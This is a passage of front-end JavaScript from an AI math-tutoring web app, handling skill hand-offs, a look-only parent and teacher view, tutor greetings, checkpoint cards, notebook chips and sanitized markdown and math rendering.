            console.error('[Rapport] Failed to check status:', error);
        }
        isRapportBuilding = false;
        return null;
    }

    /**
     * The student arrived having already chosen what to work on.
     *
     * `?skill=<id>` has been written by the skill map's "Learn it" rung and its
     * available-now list since the board shipped — and until now NOTHING read
     * it, here or on the server. Choosing a skill dropped you into a generic
     * greeting and the tutor never knew what you picked. This is that wire.
     *
     * `?prove=1` is the test-out path: hand straight to the challenge card
     * rather than starting a lesson on something they think they already know.
     *
     * The parameter is consumed once — stripped from the URL before anything
     * async runs, so a refresh (or the back button) does not silently restart
     * the skill a second time.
     */
    function takeChosenSkillFromUrl() {
        var params = new URLSearchParams(window.location.search);
        var skillId = params.get('skill');
        if (!skillId) return null;
        var prove = params.get('prove') === '1';

        params.delete('skill');
        params.delete('prove');
        var qs = params.toString();
        window.history.replaceState({}, '', window.location.pathname + (qs ? '?' + qs : ''));

        return { skillId: skillId, prove: prove };
    }

    /**
     * Put the tutor on the chosen skill, then let the student open the lesson.
     *
     * The opening line is sent AS THE STUDENT because that is what happened —
     * they tapped a skill and asked for it. Faking a tutor monologue instead
     * would leave the transcript claiming the tutor volunteered a topic the
     * student actually picked. It also means this rides the ordinary pipeline,
     * so the turn is taught and assessed like any other.
     */
    async function startChosenSkill(choice) {
        try {
            var res = await csrfFetch('/api/mastery/start-skill', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                credentials: 'include',
                body: JSON.stringify({ skillId: choice.skillId })
            });
            var data = await res.json();

            if (!res.ok) {
                // A skill cleared from above can only be proved, not taught —
                // the server says so rather than walking them through work it
                // already credited. Hand them to the challenge instead.
                if (data.proveInstead && window.MMChallengeCard) {
                    window.MMChallengeCard.launch(choice.skillId);
                    return true;
                }
                appendMessage(data.reason || "I couldn't open that one just now — pick another and we'll go.", 'ai');
                return true;
            }

            var label = data.label || choice.skillId;
            if (userInput) {
                userInput.textContent = "Let's work on " + label + '.';
                sendMessage();
            }
            return true;
        } catch (error) {
            console.error('[Chat] Could not start the chosen skill', error);
            return false;
        }
    }

    /**
     * The same two choices, for surfaces already inside chat.
     *
     * The placement ladder in the FloatingScreener has no page to navigate to —
     * the student is standing in the conversation the lesson would open in. It
     * closes its panel and calls this instead of round-tripping through
     * `?skill=`, which would reload chat out from under them.
     */
    window.MMStartSkill = {
        learn: function (skillId) { return startChosenSkill({ skillId: skillId }); },
        prove: function (skillId) {
            if (window.MMChallengeCard) window.MMChallengeCard.launch(skillId);
        }
    };

    // ── Look-only "view as" ──
    // A parent / teacher / admin viewing as a student may not write anything of
    // the student's (server: middleware/impersonation.js blocks every POST but
    // heartbeat + exit). So no greeting turn — that would run the tutor, spend
    // the child's AI minutes and roll their session. Show the child's latest
    // conversation through the write-free GET /view instead, and lock the composer.
    async function detectLookOnlyView() {
        try {
            const res = await fetch('/api/impersonation/status', { credentials: 'include' });
            if (!res.ok) return null;
            const status = await res.json();
            window.__mmLookOnly = !!status.active;
            return status.active ? status : null;
        } catch (_err) {
            return null;
        }
    }

    function lockComposerForLookOnly(name) {
        const input = document.getElementById('user-input');
        if (input) {
            input.setAttribute('contenteditable', 'false');
            input.setAttribute('aria-disabled', 'true');
            input.setAttribute('data-placeholder', `Viewing as ${name} — look-only`);
        }
        ['send-button', 'mic-button', 'attach-button', 'camera-button'].forEach((id) => {
            const el = document.getElementById(id);
            if (el) { el.disabled = true; el.setAttribute('aria-disabled', 'true'); }
        });
    }

    function showLookOnlyNotice(text) {
        if (!chatBox) return;
        const note = document.createElement('div');
        note.className = 'look-only-notice';
        note.setAttribute('role', 'status');
        // Paints its own opaque ground: the chat panel and board theme differently
        // (CLAUDE.md §12), so a transparent notice can land light-on-dark.
        note.style.cssText = 'margin:8px auto 12px;max-width:640px;padding:10px 14px;border-radius:10px;'
            + 'background:var(--cr-surface-2,#fff7e0);color:var(--cr-text,#3a2e00);'
            + 'border:1px solid var(--cr-border,#e8d48a);font-size:0.9rem;text-align:center;';
        note.textContent = text;
        chatBox.prepend(note);
    }

    async function showLookOnlyTranscript(status) {
        const name = (status.targetName || 'this student').split(' ')[0];
        lockComposerForLookOnly(name);
        try {
            const list = await fetch('/api/conversations', { credentials: 'include' }).then((r) => (r.ok ? r.json() : null));
            const id = list && (list.activeConversationId || (list.conversations && list.conversations[0] && list.conversations[0]._id));
            const data = id
                ? await fetch(`/api/conversations/${id}/view`, { credentials: 'include' }).then((r) => (r.ok ? r.json() : null))
                : null;
            if (data && data.messages && data.messages.length && typeof window.updateChatForSession === 'function') {
                window.updateChatForSession(data.conversation, data.messages);
                showLookOnlyNotice(`You're viewing ${name}'s most recent conversation. Look-only — nothing you do here changes ${name}'s account.`);
            } else {
                showLookOnlyNotice(`${name} hasn't had a conversation yet. Look-only — nothing you do here changes ${name}'s account.`);
            }
        } catch (err) {
            console.error('[LookOnly] Could not load transcript', err);
            showLookOnlyNotice(`Look-only view of ${name}'s account.`);
        }
    }

    async function getWelcomeMessage() {
        const lookOnly = await detectLookOnlyView();
        if (lookOnly) {
            await showLookOnlyTranscript(lookOnly);
            return;
        }
        try {
            // New logins always start in general chat with a fresh session.
            // Clear any pending session from sidebar — users can click sidebar
            // to resume old conversations manually.
            window.pendingActiveSession = null;

            // The student picked a skill on the way in (skill map, or the
            // placement ladder). That IS the opener — a generic "what do you
            // want to work on?" over a choice they just made reads as the
            // tutor not listening.
            var chosen = takeChosenSkillFromUrl();
            if (chosen) {
                if (chosen.prove) {
                    if (window.MMChallengeCard) {
                        window.MMChallengeCard.launch(chosen.skillId);
                        return;
                    }
                } else if (await startChosenSkill(chosen)) {
                    return;
                }
                // Fall through to the normal greeting only if the hand-off
                // failed outright — better a generic hello than a blank screen.
            }

            // Check if session messages were already loaded from sidebar
            // Skip welcome message if we restored an existing session
            if (window.sessionMessagesLoaded) {
                console.log('[Chat] Session messages already loaded, skipping welcome');
                window.sessionMessagesLoaded = false; // Reset for next time
                return;
            }

            // Check rapport building status first
            await checkRapportStatus();

            // Check if currently in mastery mode
            const inMasteryMode = window.StorageUtils
                ? StorageUtils.session.getItem('masteryModeActive') === 'true'
                : false;

            // Check if user just completed screener
            const screenerJustCompleted = window.StorageUtils
                ? StorageUtils.session.getItem('screenerJustCompleted')
                : null;
            const screenerResults = window.StorageUtils
                ? StorageUtils.session.getItem('screenerResults')
                : null;

            // Only show screener results if in mastery mode (before clearing)
            if (inMasteryMode && screenerJustCompleted === 'true' && screenerResults) {
                // User just finished screener - provide personalized welcome
                const results = JSON.parse(screenerResults);

                const message = `🎉 Great job completing the placement assessment!\n\n` +
                    `**Your Results:**\n` +
                    `• Level: θ = ${results.theta} (${results.percentile}th percentile)\n` +
                    `• Accuracy: ${results.accuracy}% on ${results.questionsAnswered} questions\n\n` +
                    `I've analyzed your responses and identified your strengths and areas for growth. ` +
                    `I'm here to help you learn at your own pace. What would you like to work on today?`;

                appendMessage(message, "ai");

                // Clear the flag so this only shows once
                if (window.StorageUtils) {
                    StorageUtils.session.removeItem('screenerJustCompleted');
                }
                return;
            }

            // Check if user just selected a badge to work on (only in mastery mode)
            const activeBadgeId = window.StorageUtils
                ? StorageUtils.session.getItem('activeBadgeId')
                : null;
            const masteryPhase = window.StorageUtils
                ? StorageUtils.session.getItem('masteryPhase')
                : null;

            // Only show badge welcome if in mastery mode
            if (inMasteryMode && activeBadgeId && masteryPhase) {
                // Fetch active badge details from backend
                try {
                    const badgeResponse = await fetch('/api/mastery/active-badge', {
                        credentials: 'include'
                    });

                    if (badgeResponse.ok) {
                        const badgeData = await badgeResponse.json();
                        const badge = badgeData.activeBadge;

                        if (badge) {
                            const tierEmoji = {
                                bronze: '🥉',
                                silver: '🥈',
                                gold: '🥇',
                                platinum: '💎'
                            };

                            const currentProgress = badge.progress || 0;
                            const currentAccuracy = badge.currentAccuracy
                                ? Math.round(badge.currentAccuracy * 100)
                                : 0;

                            let progressInfo = '';
                            if (badge.problemsCompleted > 0) {
                                progressInfo = `**Current Progress:**\n` +
                                    `• Problems: ${badge.problemsCompleted}/${badge.requiredProblems}\n` +
                                    `• Accuracy: ${currentAccuracy}%\n\n`;
                            }

                            const descriptionText = badge.description
                                ? `\n${badge.description}\n\n`
                                : '\n';

                            const message = `${tierEmoji[badge.tier] || '🏅'} Let's work on earning the **${badge.badgeName}** badge!` +
                                descriptionText +
                                `**Challenge Requirements:**\n` +
                                `• Complete ${badge.requiredProblems} problems\n` +
                                `• Maintain ${Math.round((badge.requiredAccuracy || 0.8) * 100)}% accuracy\n\n` +
                                progressInfo +
                                `I'll guide you through practice problems for **${badge.skillId}**. ` +
                                `Ready to ${badge.problemsCompleted > 0 ? 'continue' : 'start'}? Let me know!`;

                            appendMessage(message, "ai");

                            // Clear the flag so this only shows once
                            if (window.StorageUtils) {
                                StorageUtils.session.removeItem('activeBadgeId');
                            }
                            return;
                        }
                    }
                } catch (error) {
                    console.error('Error fetching badge details:', error);
                    // Fall through to normal welcome message
                }
            }

            // Check if user is in any mastery mode phase
            // If so, skip the normal welcome message (they're in a structured journey)
            if (inMasteryMode && masteryPhase) {
                // User is in mastery mode - no generic welcome needed
                console.log('[Chat] User in mastery mode, skipping generic welcome');
                return;
            }

            // ========== AUTO-EXIT MASTERY MODE ==========
            // If user navigated to chat.html (regular chat), auto-exit mastery mode
            // This happens AFTER checking for mastery-specific welcomes above
            if (inMasteryMode && window.StorageUtils) {
                console.log('[Auto-Exit] Clearing mastery mode state (user returned to chat.html)');
                StorageUtils.session.removeItem('masteryModeActive');
                StorageUtils.session.removeItem('masteryPhase');
                StorageUtils.session.removeItem('activeBadgeId');

                // Update button appearance
                if (window.updateMasteryModeButton) {
                    window.updateMasteryModeButton();
                }
            }

            // A course lesson owns its own opening line — courseCatalog fires
            // the course greeting through /api/course-chat, which introduces the
            // MODULE. Firing this generic greeting too produced a second,
            // contradictory hello that pitched old free-chat topics ("since
            // we've been focusing on geometry lately, how about…") inside an ACT
            // lesson (owner report, 2026-07-29). One lesson, one greeting.
            if (window.courseManager && window.courseManager.activeCourseSessionId) {
                console.log('[Chat] Course lesson active — course greeting owns the opener');
                return;
            }

            // AI-initiated greeting via chat endpoint
            // The AI "initiates" the conversation using context about the student
            showThinkingIndicator(true);

            // NOTE: no `skipCourse` here. The guard above is a race — courseManager
            // sets activeCourseSessionId only after /api/course-sessions returns,
            // and it clears the id whenever the view is on some other conversation,
            // so a student sitting in a course routinely reaches this line. Telling
            // the server to ignore their course made it answer with the free-chat
            // opener ("what do you want to work on today?") inside a lesson — the
            // Financial Literacy report. The server owns the answer: it greets in
            // course mode off user.activeCourseSessionId, and skipCourse stays for
            // callers that genuinely want a fresh general session.
            const res = await csrfFetch('/api/chat', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ isGreeting: true, timezone: browserTimezone() })
            });

            const data = await res.json();
            showThinkingIndicator(false);

            // Consent gate: an unconsented account gets 403d on its very first
            // greeting call — route to the consent flow instead of erroring.
            if (res.status === 403 && data.consentRequired) {
                showConsentRequiredPrompt(data);
                return;
            }

            // Continuation from the voice tutor: instead of a fresh greeting, the
            // server returns the in-progress conversation. Paint its recent tail
            // (chat + voice turns, interleaved) into the transcript so the just-
            // finished voice exchange is visible, then stop — no new greeting.
            if (data.continued && Array.isArray(data.messages)) {
                if (data.messages.length > 0 && typeof window.updateChatForSession === 'function') {
                    window.updateChatForSession(
                        { _id: data.conversationId, conversationType: 'general', boardLedger: data.boardLedger || null },
                        data.messages
                    );
                }
                return;
            }

            // The server answered in COURSE mode, which means the greeting was
            // written into the course conversation — not necessarily the one on
            // screen. Reconcile before painting, exactly as CourseManager does for
            // /api/course-chat: a rolled sitting gets a blank view, a mismatched
            // one gets a real switch (which replays the persisted greeting, so we
            // must not append it again), and a match just appends.
            if (data.isCourseGreeting && data.conversationId) {
                const showing = window.currentConversationId;
                if (data.sessionRolled && typeof window.updateChatForSession === 'function') {
                    window.updateChatForSession({
                        _id: data.conversationId,
                        conversationType: 'topic',
                        topic: (data.courseContext && data.courseContext.courseName) || null,
                        topicEmoji: '📚',
                    }, []);
                } else if (String(data.conversationId) !== String(showing)
                    && window.sidebar && typeof window.sidebar.switchSession === 'function') {
                    await window.sidebar.switchSession(data.conversationId);
                    return;   // switchSession replayed the greeting already
                }
            }

            if (data.text) {
                appendMessage(data.text, "ai");
                if (data.inlineCta) attachInlineCtaToLatestMessage(data.inlineCta);
            }
        } catch (error) {
            showThinkingIndicator(false);
            appendMessage("Hey! What do you need help with?", "ai");
        }
    }

    // Attach a server-provided call-to-action button to the latest AI
    // message bubble. Used for greeting CTAs like "Start Growth Check"
    // — one tap routes to the proper UI instead of relying on the AI
    // to interpret a "yes" reply.
    function attachInlineCtaToLatestMessage(cta) {
        if (!cta || !cta.type || !cta.label) return;

        const messages = document.querySelectorAll('.message.ai');
        const latest = messages[messages.length - 1];
        if (!latest) return;
        if (latest.querySelector('.message-cta')) return; // idempotent

        const btn = document.createElement('button');
        btn.className = 'message-cta';
        btn.dataset.ctaType = cta.type;
        btn.type = 'button';
        if (cta.emoji) {
            const span = document.createElement('span');
            span.className = 'cta-emoji';
            span.textContent = cta.emoji;
            btn.appendChild(span);
        }
        btn.appendChild(document.createTextNode(cta.label));

        btn.addEventListener('click', () => {
            btn.disabled = true;
            handleInlineCtaClick(cta);
        });

        latest.appendChild(btn);
    }

    // Route an inline-CTA action to its handler. Centralized so future
    // CTA types (Starting Point, end-of-session quiz, etc.) plug in
    // without re-templating the greeting flow.
    function handleInlineCtaClick(cta) {
        switch (cta.type) {
            case 'launch-growth-check':
            case 'launch-starting-point':
                if (window.floatingScreener) {
                    Promise.resolve(window.floatingScreener.checkAssessmentStatus())
                        .then(() => window.floatingScreener.open())
                        .catch(err => console.error('[InlineCta] open failed', err));
                } else if (typeof window.openStartingPoint === 'function') {
                    window.openStartingPoint();
                }
                break;
            case 'start-teacher-resource':
                // Record the start for the teacher ("5 of 14 started"), then load
                // the file through the normal upload path — the same worksheet
                // pipeline (and no-answer-key guard) as a student's own upload.
                if (cta.resourceId) {
                    Promise.resolve(window.csrfFetch ? window.csrfFetch(`/api/teacher-resources/${encodeURIComponent(cta.resourceId)}/start`, { method: 'POST' }) : null)
                        .catch(() => { /* the count is a nicety; never block the student */ });
                    if (typeof window.fetchAndUploadTeacherResource === 'function') {
                        window.fetchAndUploadTeacherResource(cta.resourceId, cta.resourceName || 'Assignment');
                    }
                }
                break;
            case 'launch-unit-test-out':
                // Course test-out (utils/courseMoveOn): point the session at the
                // unit checkpoint, then run it in the checkpoint panel. A miss
                // returns the student exactly where they were.
                if (cta.courseSessionId && window.floatingCheckpoint) {
                    window.csrfFetch(`/api/course-sessions/${encodeURIComponent(cta.courseSessionId)}/test-out`, { method: 'POST' })
                        .then(r => r.json())
                        .then(d => {
                            if (!d || !d.success) throw new Error((d && d.message) || 'test-out unavailable');
                            return window.floatingCheckpoint.open({ title: d.title || cta.title });
                        })
                        .catch(err => {
                            console.error('[InlineCta] test-out failed', err);
                            if (typeof showToast === 'function') showToast('Could not start the unit checkpoint — try again in a moment.', 4000);
                        });
                }
                break;
            case 'start-review-warmup':
                if (window.floatingReview) {
                    Promise.resolve(window.floatingReview.open())
                        .catch(err => console.error('[InlineCta] warm-up open failed', err));
                }
                break;
            default:
                console.warn('[InlineCta] unknown action type', cta.type);
        }
    }

    // Expose for other modules that append AI messages (e.g. streaming finalizer).
    window.attachInlineCtaToLatestMessage = attachInlineCtaToLatestMessage;

    // Result card for a checkpoint that finished below its pass mark
    // (utils/checkpointOutcome on the server). Built with textContent only.
    function showCheckpointResultCard(cp) {
        const aiMsgs = document.querySelectorAll('.message.ai');
        const latest = aiMsgs[aiMsgs.length - 1];
        if (!latest || latest.querySelector('.checkpoint-result-card')) return;

        const card = document.createElement('div');
        card.className = 'checkpoint-result-card';
        card.setAttribute('role', 'status');

        const head = document.createElement('div');
        head.className = 'checkpoint-result-card__head';
        const score = document.createElement('span');
        score.className = 'checkpoint-result-card__score';
        score.textContent = `${cp.score}%`;
        const label = document.createElement('span');
        label.className = 'checkpoint-result-card__label';
        label.textContent = cp.testOut
            ? `Not quite a test-out (${cp.passThreshold}% passes) — you're back where you left off, nothing lost.`
            : `${cp.title ? cp.title + ': ' : ''}${cp.passThreshold}% passes. Let's review, then retake it.`;
        head.append(score, label);
        card.appendChild(head);

        const prettify = (s) => String(s || '').replace(/[-_.]+/g, ' ').replace(/\b\w/g, l => l.toUpperCase());
        const rows = (cp.skillBreakdown || []).filter(s => s && s.total > 0);
        if (rows.length) {
            const list = document.createElement('ul');
            list.className = 'checkpoint-result-card__skills';
            rows.forEach(s => {
                const li = document.createElement('li');
                li.className = s.correct < s.total ? 'missed' : 'ok';
                const name = document.createElement('span');
                name.textContent = prettify(s.skill);
                const val = document.createElement('span');
                val.textContent = `${s.correct}/${s.total}`;
                li.append(name, val);
                list.appendChild(li);
            });
            card.appendChild(list);
        }

        if (!cp.testOut) {
            const actions = document.createElement('div');
            actions.className = 'checkpoint-result-card__actions';
            const review = document.createElement('button');
            review.type = 'button';
            review.className = 'checkpoint-result-card__btn primary';
            review.textContent = 'Review what I missed';
            review.addEventListener('click', () => {
                if (typeof window.mmSendChatMessage === 'function') {
                    window.mmSendChatMessage("Let's review what I missed on the checkpoint.");
                }
            });
            const retake = document.createElement('button');
            retake.type = 'button';
            retake.className = 'checkpoint-result-card__btn';
            retake.textContent = 'Retake checkpoint';
            retake.addEventListener('click', () => {
                if (window.floatingCheckpoint) {
                    Promise.resolve(window.floatingCheckpoint.open({ title: cp.title || 'Checkpoint' }))
                        .catch(err => console.error('[Checkpoint] retake open failed', err));
                }
            });
            actions.append(review, retake);
            card.appendChild(actions);
        }

        latest.appendChild(card);
    }
    window.showCheckpointResultCard = showCheckpointResultCard;

    // ── Growth Check closure ──
    // The check runs in the FloatingScreener, outside the transcript, so it
    // used to end on a stats card and silence — from a tutor who had just said
    // "come back here when you're done." Ask the server for the debrief and
    // append it as a normal tutor message: the result lands in the student's
    // own conversation, in their tutor's voice, with ONE suggested next step
    // (suggested — open chat stays the student's lead).
    let growthDebriefInFlight = false;

    async function requestGrowthCheckDebrief() {
        if (growthDebriefInFlight) return;
        growthDebriefInFlight = true;
        showThinkingIndicator(true);
        try {
            const res = await csrfFetch('/api/chat', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                credentials: 'include',
                body: JSON.stringify({ growthCheckDebrief: true }),
            });
            const data = await res.json();
            showThinkingIndicator(false);

            // Empty text = nothing owed (already delivered). Stay quiet rather
            // than appending a blank bubble.
            if (data.text) appendMessage(data.text, 'ai');
        } catch (error) {
            showThinkingIndicator(false);
            console.error('[GrowthCheck] Debrief request failed', error);
        } finally {
            growthDebriefInFlight = false;
        }
    }

    // Fired when the student taps "Continue to Learning" on the results screen.
    document.addEventListener('growth-check-complete', () => { requestGrowthCheckDebrief(); });

    // Fired on load when the server still owes a debrief — the student finished
    // on /screener.html, or closed the tab before the wrap-up.
    document.addEventListener('growth-check-debrief-pending', () => { requestGrowthCheckDebrief(); });

    // ── Review warm-up closure ──
    // Same shape as the Growth Check above, smaller moment: the warm-up runs in
    // the FloatingReview widget, and the tutor who offered it used to go quiet
    // the moment it closed. The widget hands its results back in this event;
    // the server turns them into the tutor's wrap-up with ONE suggested next
    // step, and it lands here as a normal tutor message.
    let warmupDebriefInFlight = false;

    async function requestReviewWarmupDebrief(detail) {
        if (warmupDebriefInFlight) return;
        if (!detail || !Array.isArray(detail.results) || detail.results.length === 0) return;
        warmupDebriefInFlight = true;
        showThinkingIndicator(true);
        try {
            const res = await csrfFetch('/api/chat', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                credentials: 'include',
                body: JSON.stringify({ reviewWarmupDebrief: { planned: detail.planned, results: detail.results } }),
            });
            const data = await res.json();
            showThinkingIndicator(false);
            if (data.text) appendMessage(data.text, 'ai');
        } catch (error) {
            showThinkingIndicator(false);
            console.error('[ReviewWarmup] Debrief request failed', error);
        } finally {
            warmupDebriefInFlight = false;
        }
    }

    document.addEventListener('review-warmup-complete', (e) => { requestReviewWarmupDebrief(e.detail); });

    // ── Re-entry greeting (leaving a course lesson) ──
    // getWelcomeMessage() runs exactly once, on page load, and is scoped to
    // this module. Exiting a course is an in-page mode switch: courseCatalog
    // deactivates the lesson and opens a fresh, EMPTY general conversation,
    // and updateChatForSession deliberately paints nothing for an empty one
    // ("the caller owns the greeting"). Nobody did — the student got a blank
    // transcript and silence. This is the greeting that caller asks for:
    // the same /api/chat greeting, told where the student is coming from so
    // it reads as "back to open tutoring" rather than a second hello.
    let reentryGreetingInFlight = false;

    async function requestReentryGreeting({ from, courseName } = {}) {
        if (reentryGreetingInFlight) return;
        reentryGreetingInFlight = true;
        showThinkingIndicator(true);
        try {
            const res = await csrfFetch('/api/chat', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                credentials: 'include',
                body: JSON.stringify({ isGreeting: true, returningFrom: from || 'course', courseName: courseName || undefined, timezone: browserTimezone() }),
            });
            const data = await res.json();
            showThinkingIndicator(false);
            if (data.text) {
                appendMessage(data.text, 'ai');
                if (data.inlineCta) attachInlineCtaToLatestMessage(data.inlineCta);
            }
        } catch (error) {
            showThinkingIndicator(false);
            console.error('[Reentry] Greeting request failed', error);
            appendMessage("Back to open tutoring — what do you want to work on?", 'ai');
        } finally {
            reentryGreetingInFlight = false;
        }
    }

    window.requestReentryGreeting = requestReentryGreeting;

    // ── Notebook idea offer (Live Workspace §7.6) ──
    // The tutor proposed saving an idea; render a small consent chip under its
    // message. Saving POSTs to the notebook; dismissing just removes the chip.
    function appendIdeaSaveOffer(idea, skillId) {
        const messages = document.querySelectorAll('.message.ai');
        const latest = messages[messages.length - 1];
        if (!latest || latest.querySelector('.idea-offer')) return;

        const wrap = document.createElement('div');
        wrap.className = 'idea-offer';

        const save = document.createElement('button');
        save.type = 'button';
        save.className = 'message-cta idea-offer-save';
        save.textContent = `💡 Save to my notebook: “${idea.title}”`;
        save.addEventListener('click', async () => {
            save.disabled = true;
            try {
                const res = await csrfFetch('/api/notebook', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    credentials: 'include',
                    body: JSON.stringify({ type: 'idea', title: idea.title, body: idea.body, skillId }),
                });
                if (!res.ok) throw new Error(`save failed (${res.status})`);
                save.textContent = '💡 Saved to your notebook!';
                dismiss.remove();
            } catch (err) {
                console.error('[notebook] idea save failed:', err);
                save.disabled = false;
                if (typeof showToast === 'function') showToast('Could not save that — try again.', 3000);
            }
        });

        const dismiss = document.createElement('button');
        dismiss.type = 'button';
        dismiss.className = 'idea-offer-dismiss';
        dismiss.textContent = 'No thanks';
        dismiss.setAttribute('aria-label', 'Don’t save this idea');
        dismiss.addEventListener('click', () => wrap.remove());

        wrap.appendChild(save);
        wrap.appendChild(dismiss);
        latest.appendChild(wrap);
    }

    // ── Keep a chat message in my notebook (Live Workspace §15) ──
    // The notebook is the student's, so anything said in the conversation —
    // theirs or the tutor's — can be dragged into it. Each message carries a
    // small 📓 chip that is BOTH draggable (drop it on the notebook pill) and
    // clickable (same result, for touch and keyboard). Either way it opens
    // the notebook's composer prefilled; the student confirms the save.
    //
    // Only the chip is draggable, never the bubble: `draggable` on the bubble
    // itself would hijack text selection inside it, so you couldn't highlight
    // a line of the tutor's explanation any more.

    // Strip the machine-facing markup the tutor emits so a saved note reads
    // like the message did on screen, not like the wire format.
    function notebookTextFor(raw) {
        let text = String(raw == null ? '' : raw);
        text = text.replace(/\[\/?STEPS\]/g, '');
        if (window.StripVisualTags?.stripUnrenderedVisualTags) {
            text = window.StripVisualTags.stripUnrenderedVisualTags(text);
        }
        return text.trim();
    }

    function attachNotebookChip(bubble, rawText) {
        // No notebook mounted (workspace flag off) → no chip. A control that
        // silently does nothing is worse than an absent one.
        if (!window.LWS_CHAT?.isOn?.()) return;
        if (!bubble || bubble.querySelector('.notebook-save-chip')) return;
        const text = notebookTextFor(rawText);
        if (!text) return;

        const chip = document.createElement('button');
        chip.type = 'button';
        chip.className = 'notebook-save-chip';
        chip.textContent = '📓';
        chip.draggable = true;
        chip.title = 'Keep this in my notebook — click, or drag it onto the notebook';
        chip.setAttribute('aria-label', 'Keep this message in my notebook');

        chip.addEventListener('dragstart', (e) => {
            try {
                e.dataTransfer.setData('text/plain', text);
                e.dataTransfer.effectAllowed = 'copy';
            } catch (_) { /* older browsers: the click path still works */ }
            bubble.classList.add('is-dragging-to-notebook');
        });
        chip.addEventListener('dragend', () => bubble.classList.remove('is-dragging-to-notebook'));
        chip.addEventListener('click', (e) => {
            e.stopPropagation();
            if (window.LWS_CHAT?.captureToNotebook?.(text) === false && typeof showToast === 'function') {
                showToast('Your notebook isn’t open right now.', 3000);
            }
        });

        messageActionsFor(bubble).appendChild(chip);
    }

    // Tutor bubbles keep their per-message controls (play, keep, "not what I
    // meant") in a footer row shared with the timestamp — time on the left,
    // actions on the right — instead of three buttons glued to the corners
    // over the text. Student bubbles have no footer; the chip stays in the
    // corner there. Returns the element the control should be appended to.
    function messageActionsFor(bubble) {
        if (!bubble || !bubble.classList.contains('ai')) return bubble;
        let footer = bubble.querySelector(':scope > .message-footer');
        if (!footer) {
            footer = document.createElement('div');
            footer.className = 'message-footer';
            const stamp = bubble.querySelector(':scope > .message-timestamp');
            if (stamp) footer.appendChild(stamp);
            const actions = document.createElement('div');
            actions.className = 'message-actions';
            footer.appendChild(actions);
            bubble.appendChild(footer);
        }
        return footer.querySelector('.message-actions');
    }

    // The timestamp goes first in the footer when there is one, so it reads
    // left of the actions whatever order the controls were attached in.
    function placeTimestamp(bubble, timestamp) {
        const footer = bubble.querySelector(':scope > .message-footer');
        if (footer) footer.insertBefore(timestamp, footer.firstChild);
        else bubble.appendChild(timestamp);
    }

    // ── Unified Markdown + Math renderer (marked + KaTeX) ──
    // Pipeline: protect LaTeX → marked.parse → restore with katex.renderToString
    // KaTeX renders synchronously — no FOUC, no debounce, no post-processing.
    //
    // Both `marked` and `katex` are loaded from CDN as global scripts.
    // Use `window.*` to access them reliably from this ES module.

    /**
     * Render a KaTeX math string to HTML. Returns raw LaTeX on error.
     */
    function renderKatex(math, displayMode) {
        if (!window.katex) return (displayMode ? '\\[' : '\\(') + math + (displayMode ? '\\]' : '\\)');
        // Tolerate the tutor model's split \dfrac ("\d\frac{5}{7}") in
        // already-stored history — new turns are normalized server-side.
        math = String(math).replace(/\\([dt])\s*\\(frac)\b/g, '\\$1$2').replace(/\\displaystyle\s*/g, '');
        try {
            return window.katex.renderToString(math, { displayMode, throwOnError: false, strict: false, trust: true, errorColor: '#888888' });
        } catch (e) {
            console.warn('[KaTeX] render error:', e.message);
            return (displayMode ? '\\[' : '\\(') + math + (displayMode ? '\\]' : '\\)');
        }
    }

    /**
     * Render markdown + LaTeX → sanitized HTML.
     * Protect LaTeX from markdown, parse markdown, restore LaTeX as rendered KaTeX HTML.
     */
    function renderMarkdownMath(text) {
        if (!text) return '';

        // Access CDN globals explicitly via window
        const _marked = window.marked;
        const _DOMPurify = window.DOMPurify;

        // Fail CLOSED. This used to fall through and return unsanitized HTML when
        // DOMPurify was missing, which is not a theoretical branch for a K-12
        // product: district content filters routinely block CDN hosts, and a
        // blocked sanitizer meant every message rendered raw. DOMPurify is now
        // vendored locally (see public/vendor/dompurify), so absence means
        // something is genuinely broken — render as text rather than as markup.
        if (!_DOMPurify) {
            console.error('[renderMarkdownMath] DOMPurify unavailable — rendering as plain text');
            const _esc = document.createElement('div');
            _esc.textContent = text;
            return _esc.innerHTML;
        }

        // Protect LaTeX from markdown using the shared delimiter scanner.
        // It auto-closes a stray/unbalanced delimiter at the next paragraph
        // break, so one missing `\]` can never swallow an entire explanation
        // into a single space-stripped KaTeX block. See mathDelimiters.js.
        const _protect = window.MathDelimiters && window.MathDelimiters.protectMathBlocks;

        if (!_marked || !_marked.parse) {
            console.warn('[renderMarkdownMath] marked not available, falling back to plain text');
            // Even without markdown, try to render KaTeX math
            let fallback = text;
            if (window.katex && _protect) {
                const { text: protectedText, blocks } = _protect(fallback, (i) => `@@LATEX_BLOCK_${i}@@`);
                fallback = protectedText;
                blocks.forEach((block, index) => {
                    fallback = fallback.replace(`@@LATEX_BLOCK_${index}@@`, renderKatex(block.math, block.display));
                });
            }
            return _DOMPurify ? _DOMPurify.sanitize(fallback) : fallback;
        }

        let processedText = text;

        // Protect LaTeX blocks from markdown parsing
        let latexBlocks = [];
        if (_protect) {
            const result = _protect(processedText, (i) => `@@LATEX_BLOCK_${i}@@`);
            processedText = result.text;
            latexBlocks = result.blocks;
        } else {
            console.warn('[renderMarkdownMath] MathDelimiters not loaded — math left unrendered');
        }

        // Protect inline visual HTML (SVG containers from inlineChatVisuals)
        // Uses div-depth counting to reliably match the full container,
        // regardless of nested child elements (title, caption, controls, etc.)
        const visualBlocks = [];
        {
            let _pos = 0;
            const _marker = '<div class="icv-container';
            while (_pos < processedText.length) {
                const _start = processedText.indexOf(_marker, _pos);
                if (_start === -1) break;
                let _depth = 0, _i = _start, _end = -1;
                while (_i < processedText.length) {
                    if (processedText.startsWith('<div', _i) && /^<div[\s>]/.test(processedText.slice(_i))) {
                        _depth++;
                        _i = processedText.indexOf('>', _i) + 1;
                        if (_i === 0) break; // no closing '>' found
                    } else if (processedText.startsWith('</div>', _i)) {
                        _depth--;
                        if (_depth === 0) { _end = _i + 6; break; }
                        _i += 6;
                    } else {
                        _i++;
                    }
                }
                if (_end === -1) break;
                visualBlocks.push(processedText.substring(_start, _end));
                const _ph = `@@VISUAL_BLOCK_${visualBlocks.length - 1}@@`;
                processedText = processedText.substring(0, _start) + _ph + processedText.substring(_end);
                _pos = _start + _ph.length;
            }
        }

        // Parse markdown
        let html = _marked.parse(processedText, { breaks: true });

